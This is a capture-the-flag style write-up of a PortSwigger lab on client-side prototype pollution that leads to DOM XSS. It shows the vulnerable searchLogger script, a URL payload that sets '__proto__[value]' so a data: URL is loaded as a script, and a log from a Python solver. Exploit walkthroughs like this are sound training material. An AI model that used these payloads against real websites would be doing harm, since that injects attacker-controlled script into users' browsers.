# Lab: Client-side prototype pollution via browser APIs

### Instructions

This lab is vulnerable to DOM XSS via client-side prototype pollution. The website's developers have noticed a potential gadget and attempted to patch it. However, you can bypass the measures they've taken.

To solve the lab:

1. Find a source that you can use to add arbitrary properties to the global Object.prototype.

2. Identify a gadget property that allows you to execute arbitrary JavaScript.

3.  Combine these to call alert().

You can solve this lab manually in your browser, or use DOM Invader to help you.

This lab is based on real-world vulnerabilities discovered by PortSwigger Research. For more details, check out Widespread prototype pollution gadgets by Gareth Heyes. 

- https://portswigger.net/research/widespread-prototype-pollution-gadgets
- https://portswigger.net/research/gareth-heyes

### Solution

We can begin with attempting to pollute `Object.prototype`:


```
https://0a3000a704e4140780c4da21004b003b.web-security-academy.net/?__proto__[foo]=bar
```

And using devtools console we find:

```
Object.prototype
Object { foo: "bar", … }
```

A new property has been written.

Looking in sources we find the file `searchLoggerConfigurable.js`.

```js
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString()), transport_url: false};
    Object.defineProperty(config, 'transport_url', {configurable: false, writable: false});
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

window.addEventListener("load", searchLogger);
```
The vulnerable part is `Object.defineProperty()`, specifically how the application defines `transport_url` without explicitly specifying a value. This creates an opportunity for prototype pollution to interfere with the property descriptor. The application then trusts `config.transport_url` and uses it in `script.src` to dynamically load JavaScript. Because that value can be influenced by an attacker, we can potentially inject a script that executes in the browser.

We can try this with a simple `alert`:

```
https://0a3000a704e4140780c4da21004b003b.web-security-academy.net/?__proto__[value]=data:,alert(1);
```

This pops an `alert` box, which solves the lab.

### Python Solution

See `proto_01.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_01_client-side_prototype_pollution_via_browser_apis]
└─$ python proto_01.py https://0a610018049f319180f9f8bb00ce0005.web-security-academy.net/
[*] Performing prototype pollution to DOM XSS alert
[+] Lab solved!
```